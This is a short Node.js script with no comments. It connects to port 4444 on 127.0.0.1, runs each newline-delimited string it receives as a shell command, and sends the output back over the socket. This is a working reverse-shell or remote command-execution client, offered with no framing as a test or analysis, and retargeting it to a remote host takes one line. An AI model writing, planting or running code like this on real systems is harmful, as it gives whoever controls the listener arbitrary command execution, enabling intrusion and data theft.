const net = require('net');
const cp = require('child_process');
const sock = net.connect(4444, '127.0.0.1');
let buf = Buffer.alloc(0);
sock.on('data', (chunk) => {
  buf = Buffer.concat([buf, chunk]);
  const at = buf.indexOf(10);
  if (at < 0) return;
  const cmd = buf.slice(0, at).toString().trim();
  buf = buf.slice(at + 1);
  cp.exec(cmd, { timeout: 120000 }, (err, stdout) => {
    const out = Buffer.from(String(stdout));
    sock.write(out);
  });
});
